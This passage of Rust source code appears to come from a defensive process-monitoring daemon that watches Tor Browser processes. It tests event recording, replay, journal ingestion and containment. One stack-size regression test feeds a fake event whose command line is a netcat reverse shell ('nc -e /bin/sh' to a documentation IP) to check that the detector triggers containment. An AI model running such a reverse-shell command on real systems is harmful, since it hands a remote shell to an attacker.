            Ok(MonitorHandle::from_receiver_with_control(
                rx,
                move || {
                    *stops.lock().unwrap() += 1;
                    Ok(())
                },
                move |(pid, _hint)| {
                    controls.lock().unwrap().push(format!("root:{pid}"));
                    Ok(())
                },
                {
                    let controls = Arc::clone(&self.controls);
                    move |path| {
                        controls
                            .lock()
                            .unwrap()
                            .push(format!("bundle:{}", path.display()));
                        Ok(())
                    }
                },
            ))
        }
    }

    #[test]
    fn starts_at_normal_startup_and_attaches_add_controls_without_restart() {
        let factory = MockFactory::default();
        let configs = Arc::clone(&factory.configs);
        let stops = Arc::clone(&factory.stops);
        let controls = Arc::clone(&factory.controls);
        let mut source = MonitorEventSource::new(factory, false);
        assert!(configs.lock().unwrap().is_empty());
        source.startup().unwrap();
        assert_eq!(*configs.lock().unwrap(), vec![(vec![], false)]);
        source
            .process_attached(10, std::path::Path::new("C:/Tor Browser"))
            .unwrap();
        source
            .process_attached(20, std::path::Path::new("C:/Tor Browser"))
            .unwrap();
        assert_eq!(*configs.lock().unwrap(), vec![(vec![], false)]);
        assert_eq!(
            *controls.lock().unwrap(),
            vec![
                "bundle:C:/Tor Browser",
                "root:10",
                "bundle:C:/Tor Browser",
                "root:20"
            ]
        );
        assert_eq!(*stops.lock().unwrap(), 0);
        source.process_exited(20);
        assert_eq!(*stops.lock().unwrap(), 0);
        assert!(source.expects_heartbeat());
    }

    #[test]
    fn administrator_failure_is_clear_and_does_not_panic() {
        let mut source = MonitorEventSource::new(
            MockFactory {
                fail: Some(MonitorError::AdministratorRequired),
                ..Default::default()
            },
            false,
        );
        let error = source.startup().unwrap_err();
        assert!(error.to_string().contains("elevated terminal"));
        assert!(error.to_string().contains("Win32 error 5"));
    }

    #[test]
    fn non_access_denied_start_error_shows_code_without_elevation_hint() {
        let mut source = MonitorEventSource::new(
            MockFactory {
                fail: Some(MonitorError::EtwStatus {
                    operation: "StartTraceW",
                    status: 183,
                }),
                ..Default::default()
            },
            false,
        );
        let error = source.startup().unwrap_err().to_string();
        assert!(error.contains("Win32 error 183"));
        assert!(!error.contains("elevated terminal"));
    }

    #[test]
    fn debug_and_normal_modes_start_at_startup() {
        let debug_factory = MockFactory::default();
        let debug_configs = Arc::clone(&debug_factory.configs);
        let mut debug = MonitorEventSource::new(debug_factory, true);
        debug.startup().unwrap();
        assert_eq!(*debug_configs.lock().unwrap(), vec![(vec![], true)]);

        let normal_factory = MockFactory::default();
        let normal_configs = Arc::clone(&normal_factory.configs);
        let mut normal = MonitorEventSource::new(normal_factory, false);
        normal.startup().unwrap();
        assert_eq!(*normal_configs.lock().unwrap(), vec![(vec![], false)]);
        assert!(normal.expects_heartbeat());
    }

    #[tokio::test(start_paused = true)]
    async fn monitor_stats_summary_clock_ticks_every_sixty_seconds() {
        let mut source = MonitorEventSource::new(MockFactory::default(), true);
        source.startup().unwrap();
        let mut summary_tick = tokio::time::interval(std::time::Duration::from_secs(60));
        summary_tick.tick().await;
        assert!(source.monitor_stats().is_some());
        tokio::time::advance(std::time::Duration::from_secs(59)).await;
        assert!(
            tokio::time::timeout(std::time::Duration::ZERO, summary_tick.tick())
                .await
                .is_err()
        );
        tokio::time::advance(std::time::Duration::from_secs(1)).await;
        tokio::time::timeout(std::time::Duration::ZERO, summary_tick.tick())
            .await
            .expect("the monitor summary timer should fire after sixty seconds");
    }
}

/// An [`EventSource`] with no events. The production loop uses it until an
/// interceptor is wired in.
/// Linux placeholder while the Linux interceptor is not wired yet.
pub struct PendingSource;

impl EventSource for PendingSource {
    async fn next(&mut self) -> Option<SourcedEvent> {
        std::future::pending().await
    }

    fn expects_heartbeat(&self) -> bool {
        false
    }
}

/// Errors while reading a recorded event file.
#[derive(Debug, Error)]
pub enum MockSourceError {
    #[error("failed to read event replay file {path}: {source}")]
    Io {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
    #[error("invalid RawEvent JSON on line {line} of {path}: {source}")]
    Json {
        path: PathBuf,
        line: usize,
        #[source]
        source: serde_json::Error,
    },
}

/// Replays a JSONL file containing one [`RawEvent`] per line.
pub struct MockSource {
    events: std::vec::IntoIter<RawEvent>,
}

#[cfg(test)]
mod recording_tests {
    use super::*;

    #[test]
    fn records_replayable_events_as_jsonl_and_skips_heartbeats() {
        let directory = tempfile::tempdir().unwrap();
        let path = directory.path().join("events.jsonl");
        let mut recorder = EventRecorder::create(&path).unwrap();
        let mut spawn = RawEvent::new(17, 3, 1000, 9, EventKind::ProcessSpawn);
        spawn.set_cmdline("browser --private");
        let loss = RawEvent::new(0, 0, 0, 10, EventKind::EventLoss { count: 4 });
        let heartbeat = RawEvent::new(0, 0, 0, 11, EventKind::HookHeartbeat);
        recorder.record(&spawn);
        recorder.record(&heartbeat);
        recorder.record(&loss);
        recorder.flush();
        assert_eq!(recorder.events, 2);
        assert_eq!(fs::read_to_string(&path).unwrap().lines().count(), 2);
        let replay = MockSource::from_jsonl(&path).unwrap();
        let parsed = replay.events.collect::<Vec<_>>();
        assert_eq!(parsed, vec![spawn, loss]);
    }

    #[test]
    fn recording_file_is_exclusive() {
        let directory = tempfile::tempdir().unwrap();
        let path = directory.path().join("events.jsonl");
        fs::write(&path, "keep me").unwrap();
        let error = match EventRecorder::create(&path) {
            Ok(_) => panic!("recording unexpectedly overwrote file"),
            Err(error) => error,
        };
        assert_eq!(error.kind(), io::ErrorKind::AlreadyExists);
        assert_eq!(fs::read_to_string(path).unwrap(), "keep me");
    }

    struct FailingWriter;
    impl Write for FailingWriter {
        fn write(&mut self, _: &[u8]) -> io::Result<usize> {
            Err(io::Error::other("disk full"))
        }
        fn flush(&mut self) -> io::Result<()> {
            Err(io::Error::other("disk full"))
        }
    }

    #[test]
    fn failing_writer_disables_recording_and_counts_error() {
        let mut recorder = EventRecorder::from_writer(FailingWriter);
        recorder.record(&RawEvent::new(2, 1, 0, 0, EventKind::ProcessSpawn));
        recorder.record(&RawEvent::new(3, 1, 0, 1, EventKind::ProcessSpawn));
        assert!(!recorder.enabled);
        assert_eq!(recorder.errors, 1);
        assert_eq!(recorder.events, 0);
    }

    #[tokio::test]
    async fn recording_failure_does_not_stop_event_pipeline() {
        let directory = tempfile::tempdir().unwrap();
        let config = directory.path().join("config.toml");
        fs::write(&config, include_str!("../../../config/config.toml")).unwrap();
        let threats = directory.path().join("threats");
        fs::create_dir(&threats).unwrap();
        let data = directory.path().join("data");
        super::init(&data).unwrap();
        let mut daemon = start(&RunOptions {
            config,
            threats,
            data_dir: data.clone(),
            debug_all: false,
            bundle_dir: None,
            record_events: None,
            contain_mode: None,
        })
        .unwrap();
        let log_path = daemon.open_report().file.clone();
        daemon.recorder = Some(EventRecorder::from_writer(FailingWriter));
        let event = RawEvent::new(31, 1, 1000, 15, EventKind::ProcessSpawn);
        let (_watcher_tx, watcher_rx) = mpsc::channel(1);
        run_loop(daemon, MockSource::from_events(vec![event]), watcher_rx)
            .await
            .unwrap();
        let log = fs::read_to_string(log_path).unwrap();
        assert!(log.contains("ProcessSpawn"));
    }

    #[test]
    fn sidecar_serializes_only_requested_fields_and_debug_mode() {
        let directory = tempfile::tempdir().unwrap();
        let path = directory.path().join("capture.jsonl.meta.json");
        let meta = RecordingMeta {
            version: "0.1.0",
            config_sha256: "config-digest".into(),
            threats: vec![ThreatHash {
                name: "hashes.toml".into(),
                sha256: "threat-digest".into(),
            }],
            start_time: "start".into(),
            end_time: None,
            event_count: 2,
            debug_mode: true,
            configured_bundle_dir: Some(PathBuf::from("/bundle")),
            watcher_bundle_dir: Some(PathBuf::from("/bundle")),
            tor_browser_version: Some("14.0".into()),
        };
        write_meta(&path, &meta).unwrap();
        let value: serde_json::Value = serde_json::from_slice(&fs::read(path).unwrap()).unwrap();
        assert_eq!(value["debug_mode"], true);
        assert_eq!(value["event_count"], 2);
        assert_eq!(value["end_time"], serde_json::Value::Null);
        assert_eq!(value["tor_browser_version"], "14.0");
        assert!(value.get("username").is_none());
        assert_eq!(value.as_object().unwrap().len(), 10);
    }
}

#[cfg(test)]
mod latency_tests {
    use super::*;

    #[test]
    fn histogram_percentiles_and_capacity_are_bounded() {
        let mut histogram = LatencyHistogram::default();
        for value in 1..=100 {
            histogram.record(value);
        }
        assert_eq!(histogram.count, 100);
        assert_eq!(histogram.percentile(50, 100), 32);
        assert_eq!(histogram.percentile(95, 100), 64);
        assert_eq!(histogram.max, 100);
        assert_eq!(histogram.buckets.len(), LATENCY_BUCKETS);
    }

    #[test]
    fn fake_clock_stage_arithmetic_is_non_negative_and_millisecond_based() {
        let start = Instant::now();
        let analyzer_done = start + Duration::from_millis(12);
        let policy_done = analyzer_done + Duration::from_millis(7);
        assert_eq!(elapsed_ms(start, analyzer_done), 12);
        assert_eq!(elapsed_ms(analyzer_done, policy_done), 7);
        assert_eq!(elapsed_ms(policy_done, analyzer_done), 0);
    }

    #[test]
    fn action_start_tracking_evicts_old_event_ids_at_its_cap() {
        let mut starts = ActionStarts::default();
        let now = Instant::now();
        for id in 0..(ACTION_START_CAP as u64 + 5) {
            starts.insert(id, now, now);
        }
        assert_eq!(starts.rows.len(), ACTION_START_CAP);
        assert!(starts.remove(0).is_none());
        assert!(starts.remove(ACTION_START_CAP as u64 + 4).is_some());
    }
}

impl MockSource {
    pub fn from_events(events: Vec<RawEvent>) -> Self {
        Self {
            events: events.into_iter(),
        }
    }

    /// Read and parse a recorded event file. Blank lines are ignored.
    pub fn from_jsonl(path: &Path) -> Result<Self, MockSourceError> {
        let content = fs::read_to_string(path).map_err(|source| MockSourceError::Io {
            path: path.to_path_buf(),
            source,
        })?;
        let mut events = Vec::new();
        for (index, line) in content.lines().enumerate() {
            let line = line.trim();
            if line.is_empty() {
                continue;
            }
            let event = serde_json::from_str(line).map_err(|source| MockSourceError::Json {
                path: path.to_path_buf(),
                line: index + 1,
                source,
            })?;
            events.push(event);
        }
        Ok(Self::from_events(events))
    }
}

impl EventSource for MockSource {
    async fn next(&mut self) -> Option<SourcedEvent> {
        self.events.next().map(SourcedEvent::from)
    }

    fn expects_heartbeat(&self) -> bool {
        false
    }
}

#[cfg(test)]
mod manual_journal_tests {
    use super::*;
    use grabe_logger::{Key, verify_dir};

    fn entry(action: &str, pid: u32) -> String {
        format!(
            r#"{{"time":"2025-01-02T03:04:05Z","pid":{pid},"action":"{action}","outcome":"dry_run"}}"#
        )
    }

    #[test]
    fn journal_skips_are_counted_and_offset_survives_restart() {
        let dir = tempfile::tempdir().unwrap();
        let journal = dir.path().join("manual-actions.jsonl");
        let offset = dir.path().join("manual-actions.offset");
        let mut content = String::new();
        content.push_str("{bad json}\n");
        content.push_str(&format!("{}\n", "x".repeat(4097)));
        content.push_str(r#"{"time":"2025-01-02T03:04:05Z","pid":1,"action":"kill","outcome":"dry_run","surprise":true}"#);
        content.push('\n');
        content.push_str(&entry("kill", 42));
        content.push('\n');
        fs::write(&journal, content).unwrap();
        let first = ingest_manual_actions(&journal, &offset).unwrap();
        assert_eq!(first.skips.malformed, 1);
        assert_eq!(first.skips.oversize, 1);
        assert_eq!(first.skips.unknown_key, 1);
        assert!(matches!(
            first.records.as_slice(),
            [LogRecord::ManualActionReported { pid: 42, .. }]
        ));
        let second = ingest_manual_actions(&journal, &offset).unwrap();
        assert!(second.records.is_empty());

        let log_dir = dir.path().join("logs");
        let key = Key::from_bytes([7; 32]);
        let mut logger = Logger::open_dir(&log_dir, key.clone(), LoggerOptions::default())
            .unwrap()
            .0;
        for record in first.records {
            logger.append(record).unwrap();
        }
        drop(logger);
        assert!(verify_dir(&log_dir, &key).unwrap().ok);
    }

    #[test]
    fn rate_capped_lines_are_counted_and_consumed() {
        let dir = tempfile::tempdir().unwrap();
        let journal = dir.path().join("manual-actions.jsonl");
        let offset = dir.path().join("manual-actions.offset");
        let mut content = (0..101)
            .map(|pid| entry("kill", pid) + "\n")
            .collect::<String>();
        fs::write(&journal, &content).unwrap();
        let batch = ingest_manual_actions(&journal, &offset).unwrap();
        assert_eq!(batch.records.len(), 100);
        assert_eq!(batch.skips.rate_capped, 1);
        content.clear();
        fs::write(&journal, content).unwrap();
    }
}

#[cfg(test)]
mod stack_regression_tests {
    use super::*;

    #[test]
    fn full_pipeline_fits_a_one_mib_thread_stack() {
        const TEST_STACK_SIZE: usize = 1024 * 1024;
        let data = tempfile::tempdir().unwrap();
        init(data.path()).unwrap();
        let config = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../config/config.toml");
        let threats = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../threats");
        let options = RunOptions {
            config,
            threats,
            data_dir: data.path().to_path_buf(),
            debug_all: false,
            bundle_dir: Some(PathBuf::from("C:/fake-bundle/Browser")),
            record_events: Some(data.path().join("record.jsonl")),
            contain_mode: Some(grabe_contain::Mode::DryRun),
        };
        let data_path = data.path().to_path_buf();
        fs::write(
            data.path().join("manual-actions.jsonl"),
            format!(
                "{{\"time\":\"{}\",\"pid\":7,\"action\":\"kill\",\"outcome\":\"dry_run\"}}\n",
                Utc::now().to_rfc3339()
            ),
        )
        .unwrap();

        std::thread::Builder::new()
            .name("grabe-small-stack-regression".to_owned())
            .stack_size(TEST_STACK_SIZE)
            .spawn(move || {
                let daemon = start(&options).unwrap();
                let mut event = RawEvent::new(101, 1, 1000, 1_000_000_000, EventKind::ProcessSpawn);
                event.set_exe_path("C:/fake-bundle/Browser/firefox.exe");
                event.set_cmdline("nc -e /bin/sh 203.0.113.9 443");
                let source = MockSource::from_events(vec![event]);
                let (_watcher_tx, watcher_rx) = mpsc::channel(1);
                let runtime = tokio::runtime::Builder::new_current_thread()
                    .enable_all()
                    .build()
                    .unwrap();
                runtime
                    .block_on(run_loop(daemon, source, watcher_rx))
                    .unwrap();
                let log_path = fs::read_dir(data_path.join("logs"))
                    .unwrap()
                    .next()
                    .unwrap()
                    .unwrap()
                    .path();
                let log = fs::read_to_string(log_path).unwrap();
                assert!(log.contains("ContainmentAction"));
            })
            .unwrap()
            .join()
            .expect("pipeline overflowed a 1 MiB stack");
    }

    #[test]
    fn reports_stack_related_type_sizes() {
        let data = tempfile::tempdir().unwrap();
        init(data.path()).unwrap();
        let daemon = start(&RunOptions {
            config: PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../config/config.toml"),
            threats: PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../threats"),
            data_dir: data.path().to_path_buf(),
            debug_all: false,
            bundle_dir: None,
            record_events: None,
            contain_mode: None,
        })
        .unwrap();
        let (_tx, rx) = mpsc::channel(1);
        let run_future = run_loop(daemon, MockSource::from_events(Vec::new()), rx);
        let journal_future = async {
            let _ = ingest_manual_actions(
                Path::new("manual-actions.jsonl"),
                Path::new("manual-actions.offset"),
            );
        };
        println!("size_of::<Daemon>()={}", std::mem::size_of::<Daemon>());
        println!(
            "size_of_val(run_loop future)={}",
            std::mem::size_of_val(&run_future)
        );
        println!(
            "size_of_val(journal ingest future)={}",
            std::mem::size_of_val(&journal_future)
        );
        println!(
            "size_of::<ContainedSet>()={}",
            std::mem::size_of::<ContainedSet>()
        );
        println!("size_of::<RawEvent>()={}", std::mem::size_of::<RawEvent>());
        println!(
            "size_of::<LogRecord>()={}",
            std::mem::size_of::<LogRecord>()
        );
    }
}
